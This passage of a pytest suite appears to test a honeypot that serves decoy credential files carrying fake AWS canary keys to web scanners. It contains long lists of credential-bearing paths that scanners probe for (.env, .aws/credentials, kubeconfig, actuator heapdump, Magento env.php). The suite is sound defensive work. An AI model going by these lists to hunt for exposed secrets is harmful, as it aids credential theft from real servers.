        for line in body.splitlines():
            if "PGPASSWORD='" in line:
                return line.split("PGPASSWORD='", 1)[1].split("'", 1)[0]
        raise AssertionError("no PGPASSWORD line")
    assert _pw(body1) != _pw(body2)


def test_render_zsh_history_uses_extended_history_prefix():
    body = tbenv.render_zsh_history(FAKE_TRACEBIT).decode("utf-8")
    lines = [ln for ln in body.splitlines() if ln]
    assert lines, "zsh history body must not be empty"
    # `: <unix_ts>:<elapsed>;<cmd>` is the zsh EXTENDED_HISTORY shape.
    for ln in lines:
        assert ln.startswith(": "), f"line lacks zsh extended-history prefix: {ln!r}"
        head, _, cmd = ln.partition(";")
        assert cmd, f"line missing command after ';': {ln!r}"
        ts_str, _, elapsed_str = head[2:].partition(":")
        assert ts_str.isdigit() and elapsed_str.isdigit(), f"non-numeric ts/elapsed: {ln!r}"
    # Canary export trio is present in command form.
    assert "export AWS_ACCESS_KEY_ID=AKIAFAKEEXAMPLE01" in body
    assert "aws s3" in body


def test_render_zsh_history_is_per_hit_unique():
    # Per-hit timestamps + db password mean two renders must differ.
    body1 = tbenv.render_zsh_history(FAKE_TRACEBIT)
    body2 = tbenv.render_zsh_history(FAKE_TRACEBIT)
    assert body1 != body2


@pytest.mark.parametrize("path", [
    "/.bash_history",
    "/root/.bash_history",
    "/home/ubuntu/.bash_history",
    "/home/ec2-user/.bash_history",
    "/home/node/.bash_history",
    "/@fs/root/.bash_history",
    "/@fs/home/node/.bash_history",
])
async def test_dispatch_routes_bash_history_variants_to_trap(flux_client, monkeypatch, path):
    monkeypatch.setattr(tbenv, "API_KEY", "fake-key")
    monkeypatch.setattr(tbenv, "CANARY_TRAPS_ENABLED", True)
    monkeypatch.setattr(tbenv, "_get_or_issue_canary", _fake_canary)

    resp = await flux_client.get(path, headers={"X-Forwarded-For": "203.0.113.42"})
    assert resp.status == 200
    assert resp.headers["Content-Type"] == "text/plain; charset=utf-8"
    body = await resp.read()
    assert b"export AWS_ACCESS_KEY_ID=AKIAFAKEEXAMPLE01" in body
    entries = _log_entries(flux_client.log_path)
    # Same body either way, but an `/@fs/` request is tagged for the
    # filesystem-walk population rather than the webroot one — those are
    # different scanner behaviours and shouldn't share a bucket.
    expected = "vite-fs-bash-history" if path.startswith("/@fs/") else "bash-history"
    assert entries[-1]["result"] == expected


@pytest.mark.parametrize("path", [
    "/.zsh_history",
    "/root/.zsh_history",
    "/home/node/.zsh_history",
    "/@fs/root/.zsh_history",
])
async def test_dispatch_routes_zsh_history_variants_to_trap(flux_client, monkeypatch, path):
    monkeypatch.setattr(tbenv, "API_KEY", "fake-key")
    monkeypatch.setattr(tbenv, "CANARY_TRAPS_ENABLED", True)
    monkeypatch.setattr(tbenv, "_get_or_issue_canary", _fake_canary)

    resp = await flux_client.get(path, headers={"X-Forwarded-For": "203.0.113.43"})
    assert resp.status == 200
    body = await resp.read()
    assert b"export AWS_ACCESS_KEY_ID=AKIAFAKEEXAMPLE01" in body
    entries = _log_entries(flux_client.log_path)
    expected = "vite-fs-zsh-history" if path.startswith("/@fs/") else "zsh-history"
    assert entries[-1]["result"] == expected


def test_render_vite_env_embeds_canary_in_flat_define_block():
    # The real Vite client at `/@vite/env` emits a JS module whose
    # `context.define` is a flat-key dict like `{"import.meta.env.MODE":
    # "production", "import.meta.env.VITE_API_KEY": "..."}`. Scanners
    # grep raw bytes for `VITE_*` / `AWS_*` / `AKIA` so the canary must
    # show up in both `VITE_AWS_*` slots and the bare `VITE_API_KEY`
    # slot (some dictionaries only key on the latter).
    body = tbenv.render_vite_env(FAKE_TRACEBIT).decode("utf-8")
    assert "context.define" in body
    assert '"import.meta.env.VITE_API_KEY":"AKIAFAKEEXAMPLE01"' in body
    assert '"import.meta.env.VITE_AWS_ACCESS_KEY_ID":"AKIAFAKEEXAMPLE01"' in body
    assert (
        '"import.meta.env.VITE_AWS_SECRET_ACCESS_KEY":'
        '"wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"' in body
    )
    assert (
        '"import.meta.env.VITE_AWS_SESSION_TOKEN":'
        '"FwoGZXIvYXdzEXAMPLEFAKE="' in body
    )
    assert '"import.meta.env.MODE":"production"' in body


def test_render_vite_env_is_per_hit_unique():
    # Per-hit `VITE_APP_ID`, `VITE_S3_BUCKET` suffix, and `VITE_SENTRY_DSN`
    # project/org/public-key vary across renders so the response body
    # can't be cross-sensor fingerprinted.
    body1 = tbenv.render_vite_env(FAKE_TRACEBIT)
    body2 = tbenv.render_vite_env(FAKE_TRACEBIT)
    assert body1 != body2


def test_render_vite_env_does_not_embed_fixed_synthetic_secret():
    # Per-hit synthetic Sentry public key must differ between renders —
    # a hardcoded literal here would fingerprint the fleet by sharing
    # the same string across every sensor (the same regression that hit
    # wp-config / application.yml in April 2026).
    def _sentry_key(body: bytes) -> str:
        text = body.decode("utf-8")
        marker = "VITE_SENTRY_DSN"
        assert marker in text
        # "...VITE_SENTRY_DSN":"https://<pubkey>@o<org>.ingest.sentry.io/<proj>"
        dsn = text.split(marker, 1)[1].split('"', 3)[2]
        assert dsn.startswith("https://"), dsn
        return dsn.split("https://", 1)[1].split("@", 1)[0]
    a = _sentry_key(tbenv.render_vite_env(FAKE_TRACEBIT))
    b = _sentry_key(tbenv.render_vite_env(FAKE_TRACEBIT))
    assert a != b


async def test_dispatch_routes_vite_env_to_trap(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "API_KEY", "fake-key")
    monkeypatch.setattr(tbenv, "CANARY_TRAPS_ENABLED", True)
    monkeypatch.setattr(tbenv, "_get_or_issue_canary", _fake_canary)

    resp = await flux_client.get(
        "/@vite/env",
        headers={"X-Forwarded-For": "203.0.113.44"},
    )
    assert resp.status == 200
    assert resp.headers["Content-Type"] == "application/javascript; charset=utf-8"
    body = await resp.read()
    assert b"AKIAFAKEEXAMPLE01" in body
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == "vite-env"


async def test_vite_env_404s_without_api_key(flux_client, monkeypatch):
    # Keyless deployments must 404 the canary-backed paths — dispatch
    # requires `TRACEBIT_API_KEY` on top of `CANARY_TRAPS_ENABLED`.
    monkeypatch.setattr(tbenv, "API_KEY", "")
    monkeypatch.setattr(tbenv, "CANARY_TRAPS_ENABLED", True)

    resp = await flux_client.get(
        "/@vite/env",
        headers={"X-Forwarded-For": "203.0.113.45"},
    )
    assert resp.status == 404


@pytest.mark.parametrize("path", ["/trace.axd", "/trace.axd?id=1", "/Trace.axd", "/trace.axd/"])
async def test_dispatch_routes_trace_axd_to_trap(flux_client, monkeypatch, path):
    """A ``/trace.axd`` hit — with or without the ``?id=<n>`` query,
    trailing slash, or case variation — must dispatch to the ASP.NET
    trace canary, not to tarpit or 404. The IIS Server + X-AspNet-Version
    headers accompany the body so a scanner that fingerprints the
    platform first still takes the follow-up hop."""
    monkeypatch.setattr(tbenv, "API_KEY", "fake-key")
    monkeypatch.setattr(tbenv, "CANARY_TRAPS_ENABLED", True)
    monkeypatch.setattr(tbenv, "_get_or_issue_canary", _fake_canary)

    resp = await flux_client.get(
        path,
        headers={"X-Forwarded-For": "203.0.113.46"},
    )
    assert resp.status == 200
    assert resp.headers["Content-Type"].startswith("text/html")
    assert resp.headers["Server"].startswith("Microsoft-IIS/")
    assert resp.headers.get("X-AspNet-Version")
    body = await resp.read()
    assert b"AKIAFAKEEXAMPLE01" in body
    assert b"Server Variables" in body
    entries = _log_entries(flux_client.log_path)
    assert entries[-1]["result"] == "trace-axd"


def test_htpasswd_falls_back_to_default_username_when_tracebit_missing():
    # Canary issuance can fail (quota / network); fall back to the same
    # generic `deploy` user as `.pgpass` rather than an empty username
    # that would make the line parse-invalid.
    body = tbenv.render_htpasswd({}).decode("utf-8")
    first_line = body.splitlines()[0]
    user, hash_ = first_line.split(":", 1)
    assert user == "deploy"
    assert hash_.startswith("$2y$10$")


def test_node_deps_canary_password_falls_back_to_synthetic_when_tracebit_missing():
    # If the Tracebit issuance failed, _node_deps_canary_userinfo falls
    # back to _fake_db_password() — never a fixed literal. This protects
    # against fleet-wide fingerprinting when canary minting hits a quota
    # ceiling.
    user_a, pw_a, host_a = tbenv._node_deps_canary_userinfo({})
    user_b, pw_b, host_b = tbenv._node_deps_canary_userinfo({})
    assert host_a == host_b == "npm.internal-tools.lan"
    assert user_a == user_b == "deploy"
    assert pw_a and pw_b, "fallback password must not be empty"
    assert pw_a != pw_b, "fallback password must be per-call unique"


def test_ssh_config_and_known_hosts_return_empty_when_ssh_missing():
    # If Tracebit didn't return an ssh block (e.g. the handler was asked
    # for aws-only by mistake), the config/known_hosts traps must render
    # an empty body rather than spraying a truncated IdentityFile stub or
    # a bare ``ssh-ed25519 AAAA`` line with no host.
    for r in ({"aws": {}}, {}, {"ssh": None}, {"ssh": {}}):
        assert tbenv.render_ssh_config(r) == b""
        assert tbenv.render_known_hosts(r) == b""


def test_ssh_renderers_base64_decode_tracebit_values():
    # Tracebit Community returns sshPrivateKey / sshPublicKey as base64
    # over the on-wire JSON. If flux serves the base64 verbatim on /id_rsa
    # an attacker running `ssh -i stolen_id_rsa` gets "invalid format" and
    # the canary never fires — which matches the dashboard reality of ~5
    # SSH canaries ever issued despite ~700 SSH-path hits/30d. Lock in the
    # decode so a future edit can't silently regress it.
    real_priv = "-----BEGIN OPENSSH PRIVATE KEY-----\nABC123\n-----END OPENSSH PRIVATE KEY-----\n"
    real_pub = "ssh-ed25519 AAAAC3Nza... canary@flux\n"
    response = {
        "ssh": {
            "sshPrivateKey": base64.b64encode(real_priv.encode()).decode(),
            "sshPublicKey": base64.b64encode(real_pub.encode()).decode(),
        },
    }
    assert tbenv.render_ssh_private_key(response).startswith(b"-----BEGIN OPENSSH PRIVATE KEY-----")
    assert tbenv.render_ssh_public_key(response).startswith(b"ssh-ed25519 ")
    assert b"ssh-ed25519 " in tbenv.render_authorized_keys(response)
    # ``format_env_payload`` deliberately names its env var ``_B64`` and
    # ships the raw base64 — scanners that exfil the line can decode it
    # themselves, and we don't want to double-decode.
    env_body = tbenv.format_env_payload(response)
    assert f"SSH_PRIVATE_KEY_B64={response['ssh']['sshPrivateKey']}" in env_body


def test_ssh_renderers_fallback_when_value_is_raw_pem():
    # Defensive: if the upstream format ever flips back to raw PEM
    # (or the fixture in tests passes PEM, as some older tests do), a
    # PEM string isn't valid base64 — the decoder falls through to the
    # raw value rather than exploding.
    response = {
        "ssh": {
            "sshPrivateKey": "-----BEGIN OPENSSH PRIVATE KEY-----\nFAKEKEY\n-----END OPENSSH PRIVATE KEY-----",
            "sshPublicKey": "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIFAKE canary@flux",
        },
    }
    assert b"BEGIN OPENSSH PRIVATE KEY" in tbenv.render_ssh_private_key(response)
    assert b"ssh-ed25519 AAAA" in tbenv.render_ssh_public_key(response)
    assert b"ssh-ed25519 AAAA" in tbenv.render_authorized_keys(response)


def test_render_env_production_database_url_is_parseable():
    # The DB password is random per hit and gets inlined into a postgres://
    # userinfo component. It must stay parseable so the rendered .env is
    # credible — secrets.token_urlsafe uses only [A-Za-z0-9_-], none of
    # which need percent-encoding inside URL userinfo.
    from urllib.parse import urlsplit
    body = tbenv.render_env_production(FAKE_TRACEBIT).decode("utf-8")
    db_line = next(line for line in body.splitlines() if line.startswith("DATABASE_URL="))
    parsed = urlsplit(db_line.split("=", 1)[1])
    assert parsed.scheme == "postgresql"
    assert parsed.username == "prod_rw"
    assert parsed.password  # non-empty
    assert parsed.hostname == "db.internal"


def test_render_actuator_env_json_is_valid_and_per_hit_unique():
    # The actuator /env response MUST parse as JSON (scanners filter on shape)
    # and MUST embed a per-hit DB password — a fixed literal would fingerprint
    # every sensor identically (see the README "per-hit and Tracebit-backed"
    # design principle).
    body1 = tbenv.render_actuator_env_json(FAKE_TRACEBIT).decode("utf-8")
    payload = json.loads(body1)
    assert payload["activeProfiles"] == ["production"]
    sources = {s["name"]: s for s in payload["propertySources"]}
    assert "systemEnvironment" in sources
    assert sources["systemEnvironment"]["properties"]["AWS_ACCESS_KEY_ID"]["value"] \
        == "AKIAFAKEEXAMPLE01"
    app_source = next(s for name, s in sources.items() if name.startswith("applicationConfig"))
    pw1 = app_source["properties"]["spring.datasource.password"]["value"]
    assert pw1, "password must not be empty"
    # Second call mints a new synthetic password — never reused.
    body2 = tbenv.render_actuator_env_json(FAKE_TRACEBIT).decode("utf-8")
    pw2 = json.loads(body2)["propertySources"][2]["properties"]["spring.datasource.password"]["value"]
    assert pw1 != pw2


def test_render_actuator_configprops_is_valid_and_per_hit_unique():
    body1 = tbenv.render_actuator_configprops(FAKE_TRACEBIT).decode("utf-8")
    payload = json.loads(body1)
    beans = payload["contexts"]["application"]["beans"]
    ds = beans["spring.datasource-org.springframework.boot.autoconfigure.jdbc.DataSourceProperties"]
    assert ds["prefix"] == "spring.datasource"
    pw1 = ds["properties"]["password"]
    assert pw1
    aws_bean = beans["cloud.aws-org.springframework.cloud.aws.core.region.StaticRegionProvider"]
    assert aws_bean["properties"]["accessKey"] == "AKIAFAKEEXAMPLE01"
    body2 = tbenv.render_actuator_configprops(FAKE_TRACEBIT).decode("utf-8")
    pw2 = json.loads(body2)["contexts"]["application"]["beans"][
        "spring.datasource-org.springframework.boot.autoconfigure.jdbc.DataSourceProperties"
    ]["properties"]["password"]
    assert pw1 != pw2


def test_render_actuator_health_is_valid_and_per_hit_unique():
    body1 = tbenv.render_actuator_health(FAKE_TRACEBIT).decode("utf-8")
    payload = json.loads(body1)
    assert payload["status"] == "UP"
    db_url1 = payload["components"]["db"]["details"]["url"]
    assert db_url1.startswith("jdbc:postgresql://prod_rw:")
    redis_url1 = payload["components"]["redis"]["details"]["url"]
    body2 = tbenv.render_actuator_health(FAKE_TRACEBIT).decode("utf-8")
    p2 = json.loads(body2)
    assert p2["components"]["db"]["details"]["url"] != db_url1
    assert p2["components"]["redis"]["details"]["url"] != redis_url1


def test_render_actuator_mappings_is_valid_json():
    body = tbenv.render_actuator_mappings(FAKE_TRACEBIT).decode("utf-8")
    payload = json.loads(body)
    handlers = payload["contexts"]["application"]["mappings"]["dispatcherServlets"]["dispatcherServlet"]
    # Webhook handler embeds the canary access key id in the URL pattern.
    assert any("AKIAFAKEEXAMPLE01" in h.get("predicate", "") for h in handlers)


def test_render_actuator_threaddump_is_valid_json():
    body = tbenv.render_actuator_threaddump(FAKE_TRACEBIT).decode("utf-8")
    payload = json.loads(body)
    assert any(
        "AKIAFAKEEXAMPLE01" in t.get("threadName", "")
        for t in payload["threads"]
    ), "at least one thread name must carry the canary access key id"
    # Every thread MUST have the threadState field — scanners filter on shape.
    assert all("threadState" in t for t in payload["threads"])


def test_render_actuator_heapdump_carries_canary_in_raw_bytes():
    body = tbenv.render_actuator_heapdump(FAKE_TRACEBIT)
    # Heap dump harvesters grep raw bytes for AKIA / AWS_SECRET_ACCESS_KEY.
    assert b"AWS_ACCESS_KEY_ID=AKIAFAKEEXAMPLE01" in body
    assert b"AWS_SECRET_ACCESS_KEY=wJalrXUtnFEMI" in body
    # HPROF magic header so a content-sniffer accepts the response.
    assert body.startswith(b"JAVA PROFILE 1.0.2\x00")
    # Subsequent calls embed a different DB password (per-hit unique).
    other = tbenv.render_actuator_heapdump(FAKE_TRACEBIT)
    assert other != body


def test_render_actuator_logfile_carries_canary_and_per_hit_unique():
    body1 = tbenv.render_actuator_logfile(FAKE_TRACEBIT).decode("utf-8")
    # Grep-style harvest pattern — the same one heapdump tests assert.
    assert "AWS_ACCESS_KEY_ID=AKIAFAKEEXAMPLE01" in body1
    assert "AWS_SECRET_ACCESS_KEY=wJalrXUtnFEMI" in body1
    # JDBC URL with embedded password — per-hit synthetic, never a fixed literal.
    import re
    m = re.search(r"jdbc:postgresql://prod_rw:([^@]+)@db\.internal", body1)
    assert m, "logfile must embed a JDBC URL with the per-hit DB password"
    pw1 = m.group(1)
    body2 = tbenv.render_actuator_logfile(FAKE_TRACEBIT).decode("utf-8")
    pw2 = re.search(r"jdbc:postgresql://prod_rw:([^@]+)@db\.internal", body2).group(1)
    assert pw1 != pw2, "DB password must be per-hit unique"


def test_render_actuator_jolokia_list_is_valid_and_carries_canary():
    body = tbenv.render_actuator_jolokia_list(FAKE_TRACEBIT).decode("utf-8")
    payload = json.loads(body)
    # Jolokia v1 response shape — scanners filter on these fields.
    assert payload["status"] == 200
    assert payload["request"] == {"type": "list"}
    assert "value" in payload
    # DiagnosticCommand MBean — the JMX RCE primitive scanners chase.
    diag = payload["value"]["com.sun.management"]["type=DiagnosticCommand"]
    assert "vmCommandLine" in diag["op"]
    # AWS canary embedded in the Runtime MBean's InputArguments description.
    runtime = payload["value"]["java.lang"]["type=Runtime"]
    assert "AKIAFAKEEXAMPLE01" in runtime["attr"]["InputArguments"]["desc"]
    assert "AKIAFAKEEXAMPLE01" in runtime["attr"]["SystemProperties"]["desc"]


def test_render_actuator_flyway_is_valid_and_carries_canary():
    body = tbenv.render_actuator_flyway(FAKE_TRACEBIT).decode("utf-8")
    payload = json.loads(body)
    migrations = payload["contexts"]["application"]["flywayBeans"]["flyway"]["migrations"]
    # Init migration's description leaks the canary AWS access key id.
    assert any(
        "AKIAFAKEEXAMPLE01" in m.get("description", "") for m in migrations
    ), "at least one migration must carry the canary in its description"
    # Per-hit DB password — never a fixed literal across two renders.
    import re
    m1 = re.search(r"db password='([^']+)'", body)
    assert m1, "init migration must embed a per-hit DB password"
    body2 = tbenv.render_actuator_flyway(FAKE_TRACEBIT).decode("utf-8")
    m2 = re.search(r"db password='([^']+)'", body2)
    assert m1.group(1) != m2.group(1), "DB password must be per-hit unique"


def test_render_actuator_scheduledtasks_is_valid_and_carries_canary():
    body = tbenv.render_actuator_scheduledtasks(FAKE_TRACEBIT).decode("utf-8")
    payload = json.loads(body)
    # Spring 2.x scheduledtasks shape — scanners filter on these buckets.
    for bucket in ("cron", "fixedDelay", "fixedRate", "custom"):
        assert bucket in payload
    # Canary in the WebhookPoller task target URL.
    targets = [c["runnable"]["target"] for c in payload["cron"]]
    assert any("AKIAFAKEEXAMPLE01" in t for t in targets)


def test_render_actuator_refresh_is_valid_and_carries_canary():
    body = tbenv.render_actuator_refresh(FAKE_TRACEBIT).decode("utf-8")
    payload = json.loads(body)
    # Real /refresh returns a JSON array of property names.
    assert isinstance(payload, list)
    # The list steers the next probe at `/actuator/env` by listing
    # credential-bearing property names.
    assert "spring.datasource.password" in payload
    assert any("AKIAFAKEEXAMPLE01" in p for p in payload)


def test_render_actuator_trace_is_valid_and_carries_canary():
    body = tbenv.render_actuator_trace(FAKE_TRACEBIT).decode("utf-8")
    payload = json.loads(body)
    assert "traces" in payload
    # AWS SigV4 Authorization header on a recent trace carries the access key id.
    auth_headers = []
    for t in payload["traces"]:
        h = t.get("request", {}).get("headers", {})
        if "authorization" in h:
            auth_headers.extend(h["authorization"])
    joined = " ".join(auth_headers)
    assert "AKIAFAKEEXAMPLE01" in joined
    # Webhook URL on one trace carries the access key as a query param.
    uris = [t.get("request", {}).get("uri", "") for t in payload["traces"]]
    assert any("api_key=AKIAFAKEEXAMPLE01" in u for u in uris)


def test_render_gcp_service_account_json_is_valid_and_carries_canary():
    body = tbenv.render_gcp_service_account_json(FAKE_TRACEBIT).decode("utf-8")
    payload = json.loads(body)
    # The first thing a harvester filters on.
    assert payload["type"] == "service_account"
    # AWS canary embedded in the private_key body (idiomatic grep target).
    assert "wJalrXUtnFEMI" in payload["private_key"]
    # Required GCP-shape fields so SDK validators accept the file.
    for field_name in ("project_id", "private_key_id", "client_email", "token_uri"):
        assert payload[field_name], f"required field {field_name} missing"
    # private_key_id is shaped like a 40-char lowercase hex
    assert len(payload["private_key_id"]) == 40
    assert payload["private_key_id"] == payload["private_key_id"].lower()


def test_render_terraform_tfvars_carries_canary():
    body = tbenv.render_terraform_tfvars(FAKE_TRACEBIT).decode("utf-8")
    assert 'aws_access_key = "AKIAFAKEEXAMPLE01"' in body
    assert 'aws_secret_key = "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"' in body
    # Per-hit DB password — never a fixed literal.
    import re
    m1 = re.search(r'db_password = "([^"]+)"', body)
    assert m1
    body2 = tbenv.render_terraform_tfvars(FAKE_TRACEBIT).decode("utf-8")
    m2 = re.search(r'db_password = "([^"]+)"', body2)
    assert m1.group(1) != m2.group(1)


def test_render_terraform_tfvars_json_is_valid_json():
    body = tbenv.render_terraform_tfvars_json(FAKE_TRACEBIT).decode("utf-8")
    payload = json.loads(body)
    assert payload["aws_access_key"] == "AKIAFAKEEXAMPLE01"
    assert payload["aws_secret_key"] == "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"
    assert payload["db_password"]


def test_render_k8s_secret_manifest_carries_canary_in_both_forms():
    """Secret `data:` block base64-encodes the canary (real Secret shape);
    the Deployment `env:` block ALSO carries it as plaintext so a raw-byte
    grep that skips base64 blobs still finds it. Both must be present."""
    body = tbenv.render_k8s_secret_manifest(FAKE_TRACEBIT).decode("utf-8")
    # Plaintext canary in the Deployment env block.
    assert 'value: "AKIAFAKEEXAMPLE01"' in body
    assert 'value: "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"' in body
    # Base64-encoded canary in the Secret data block.
    ak_b64 = base64.b64encode(b"AKIAFAKEEXAMPLE01").decode()
    sk_b64 = base64.b64encode(b"wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY").decode()
    assert f"AWS_ACCESS_KEY_ID: {ak_b64}" in body
    assert f"AWS_SECRET_ACCESS_KEY: {sk_b64}" in body
    # Multi-document YAML shape — one Secret, one ConfigMap, one Deployment.
    assert body.count("---") >= 3
    assert "kind: Secret" in body
    assert "kind: ConfigMap" in body
    assert "kind: Deployment" in body


def test_render_k8s_secret_manifest_db_password_is_per_hit_unique():
    """DB_PASSWORD in the Secret `data:` block is a per-hit synthetic; two
    consecutive renders must not share the same base64 blob (would let a
    scanner cross-sensor fingerprint the fleet)."""
    def _db(body: str) -> str:
        for line in body.splitlines():
            if "DB_PASSWORD:" in line:
                return line.split(":", 1)[1].strip()
        raise AssertionError("no DB_PASSWORD line in Secret manifest")
    body1 = tbenv.render_k8s_secret_manifest(FAKE_TRACEBIT).decode("utf-8")
    body2 = tbenv.render_k8s_secret_manifest(FAKE_TRACEBIT).decode("utf-8")
    assert _db(body1) != _db(body2)


@pytest.mark.parametrize("path", [
    # actuator-logfile family
    "/actuator/logfile",
    "/manage/logfile",
    "/management/logfile",
    "/api/actuator/logfile",
    "/app/actuator/logfile",
    "/backend/actuator/logfile",
    # actuator-trace family (1.x name + 2.x rename to httptrace)
    "/actuator/trace",
    "/actuator/httptrace",
    "/app/actuator/trace",
    "/backend/actuator/trace",
    "/api/actuator/httptrace",
    # new /app/ + /backend/ prefixes on existing actuator handlers
    "/app/actuator/env",
    "/backend/actuator/env",
    "/app/actuator/heapdump",
    "/backend/actuator/heapdump",
    "/app/actuator/configprops",
    "/backend/actuator/configprops",
    "/app/actuator/health",
    "/backend/actuator/health",
    "/app/actuator/mappings",
    "/backend/actuator/mappings",
    "/app/actuator/threaddump",
    "/backend/actuator/threaddump",
    # terraform-tfvars + .json sibling
    "/terraform.tfvars",
    "/.terraform/terraform.tfvars",
    "/terraform.tfvars.json",
    "/.terraform/terraform.tfvars.json",
    # gcp-credentials-json family
    "/gcp-credentials.json",
    "/config/gcp-credentials.json",
    "/api/credentials.json",
    "/private/credentials.json",
    "/backend/credentials.json",
    "/app/credentials.json",
    # env-production webroot-prefix expansion
    "/backend/.env",
    "/backend/.env.production",
    "/backend/.env.local",
    "/backend/.env.dev",
    "/backend/.env.staging",
    "/api/.env",
    "/api/.env.production",
    "/api/.env.local",
    # /env.* (no leading dot) alias additions
    "/env.bak",
    "/env.txt",
    # phpinfo alias additions (underscore + extensionless + 1-2 char variants)
    "/php_info.php",
    "/phpinfo",
    "/pinfo.php",
    "/i.php",
    "/pi.php",
    # gcp-credentials-json alias additions
    "/.gcp/credentials.json",
    "/google-credentials.json",
    "/service_account.json",
    "/gcp-key.json",
    # aws-credentials-file backup-rotation variants
    "/.aws/credentials.bak",
    "/.aws/credentials.old",
    # terraform-tfstate webroot-prefix variants
    "/terraform/terraform.tfstate",
    "/infra/terraform.tfstate",
    "/infrastructure/terraform.tfstate",
    "/ops/terraform.tfstate",
    # aws-credentials-csv — AWS Console IAM-user-creation download
    # and its scanner-dictionary siblings.
    "/credentials.csv",
    "/aws-credentials.csv",
    "/aws_credentials.csv",
    "/new_user_credentials.csv",
    "/iam-credentials.csv",
    "/iam_credentials.csv",
    "/admin/credentials.csv",
    "/users/credentials.csv",
    "/iam/credentials.csv",
    "/app/credentials.csv",
    "/backend/credentials.csv",
    "/api/credentials.csv",
    "/private/credentials.csv",
    "/backup/credentials.csv",
    # aws-access-keys-csv — two-column "Create access key" download
    # and the deprecated root-account access-key download.
    "/accesskeys.csv",
    "/access_keys.csv",
    "/access-keys.csv",
    "/accesskey.csv",
    "/rootkey.csv",
    "/root_key.csv",
    "/root-key.csv",
    "/aws-access-keys.csv",
    "/aws_access_keys.csv",
    # kubeconfig alias variants (leading-dot, dash-separated, kubectl-file,
    # subdir-prefix, Rancher-download endpoint).
    "/.kubeconfig",
    "/kube-config",
    "/kubectl.yaml",
    "/kubectl.yml",
    "/config/kubeconfig",
    "/admin/kubeconfig",
    "/kubernetes/config",
    "/api/v1/clusters/kubeconfig/k8s",
    # k8s-secret-manifest — Secret / Deployment / ConfigMap YAML paths.
    "/kubernetes.yaml",
    "/kubernetes.yml",
    "/kubernetes/secrets.yaml",
    "/kubernetes/secrets.yml",
    "/kubernetes/secret.yaml",
    "/kubernetes/secret.yml",
    "/kubernetes/deployment.yaml",
    "/kubernetes/deployment.yml",
    "/kubernetes/configmap.yaml",
    "/kubernetes/configmap.yml",
    "/k8s/secrets.yaml",
    "/k8s/secrets.yml",
    "/k8s/secret.yaml",
    "/k8s/deployment.yaml",
    "/k8s/deployment.yml",
    # Magento env.php family — each variant must resolve to a CanaryTrap
    # entry (owned by `magento-env`, not folded into `env-vault`).
    "/app/etc/env.php",
    "/app/etc/env.php.bak",
    "/app/etc/env.php.old",
    "/app/etc/env.php.save",
    "/app/etc/env.php.swp",
    "/app/etc/env.php.dist",
    "/app/etc/env.sample.php",
    "/magento/app/etc/env.php",
    "/magento2/app/etc/env.php",
    "/shop/app/etc/env.php",
    "/store/app/etc/env.php",
    "/app/etc/local.xml",
    "/app/etc/config.php",
    "/var/www/html/app/etc/env.php",
    "/var/www/app/etc/env.php",
    "/srv/www/app/etc/env.php",
    "/usr/share/nginx/html/app/etc/env.php",
    "/var/www/html/magento/app/etc/env.php",
    "/var/www/html/magento2/app/etc/env.php",
    "/%61%70%70/%65%74%63/%65%6e%76.%70%68%70",
])
def test_new_canary_trap_paths_dispatch(path):
    assert path.lower() in tbenv._TRAP_BY_PATH, (
        f"{path!r} should be a CanaryTrap entry"
    )


@pytest.mark.parametrize("path", [
    "/app/etc/env.php",
    "/magento/app/etc/env.php",
    "/magento2/app/etc/env.php",
    "/shop/app/etc/env.php",
    "/store/app/etc/env.php",
    "/var/www/html/app/etc/env.php",
    "/app/etc/local.xml",
    "/app/etc/config.php",
])
def test_magento_env_trap_uses_own_trap_kind(path):
    """Regression: `/app/etc/env.php` and its siblings must dispatch to
    the `magento-env` renderer (not fold into the generic `env-vault` or
    tarpit). Merchant-side leak surface is distinct — grep-based
    harvesters key off `crypt.key` / `admin_url_secret` / Magento-shaped
    slots, not just AKIA bytes."""
    trap = tbenv._TRAP_BY_PATH[path.lower()]
    assert trap.name == "magento-env", (
        f"{path!r} routes to {trap.name!r}; expected magento-env"
    )


def test_render_magento_env_php_shape_and_per_hit_uniqueness():
    """Body must look like a real Magento 2 env.php PHP array — `<?php
    return array(...)` — and every credential-shaped slot (crypt.key,
    DB password, session password, AMQP password, admin URL secret,
    admin frontName) must differ across two consecutive renders so the
    fleet isn't fingerprintable by a fixed literal."""
    body_1 = tbenv.render_magento_env_php(FAKE_TRACEBIT).decode("utf-8")
    body_2 = tbenv.render_magento_env_php(FAKE_TRACEBIT).decode("utf-8")
    assert body_1.startswith("<?php\nreturn array (\n")
    assert body_1.rstrip().endswith(");")
    for marker in (
        "'crypt' => ",
        "'key' => '",
        "'db' => ",
        "'connection' => ",
        "'session' => ",
        "'redis' => ",
        "'queue' => ",
        "'amqp' => ",
        "'aws_s3' => ",
        "'MAGE_MODE' => 'production'",
        "'admin_url_secret' => '",
        "'frontName' => 'admin_",
    ):
        assert marker in body_1, f"missing {marker!r} in Magento env.php render"
    # AWS canary lands in the S3 slot in both renders.
    assert "'access_key' => 'AKIAFAKEEXAMPLE01'" in body_1
    assert "'access_key' => 'AKIAFAKEEXAMPLE01'" in body_2
    # But the two bodies differ — per-hit random fields prevent a fixed
    # cross-sensor fingerprint.
    assert body_1 != body_2


def test_magento_env_paths_do_not_match_tarpit():
    """Tarpit dispatch runs before CanaryTrap lookup. Any Magento env.php
    variant that matched `is_tarpit_path` would drip junk bytes forever
    without embedding the AWS canary — cover the full path set against
    the regression."""
    for path in (
        "/app/etc/env.php",
        "/app/etc/env.php.bak",
        "/magento/app/etc/env.php",
        "/magento2/app/etc/env.php",
        "/shop/app/etc/env.php",
        "/store/app/etc/env.php",
        "/app/etc/local.xml",
        "/app/etc/config.php",
        "/var/www/html/app/etc/env.php",
    ):
        assert not tbenv.is_tarpit_path(path), (
            f"{path!r} matches is_tarpit_path — tarpit would shadow the "
            f"magento-env canary trap"
        )


@pytest.mark.parametrize("path,expected_trap", [
    # Canonical direct-file leaks — the four secret-shaped files every
    # Rails app ships.
    ("/config/database.yml", "rails-database-yml"),
    ("/config/secrets.yml", "rails-secrets-yml"),
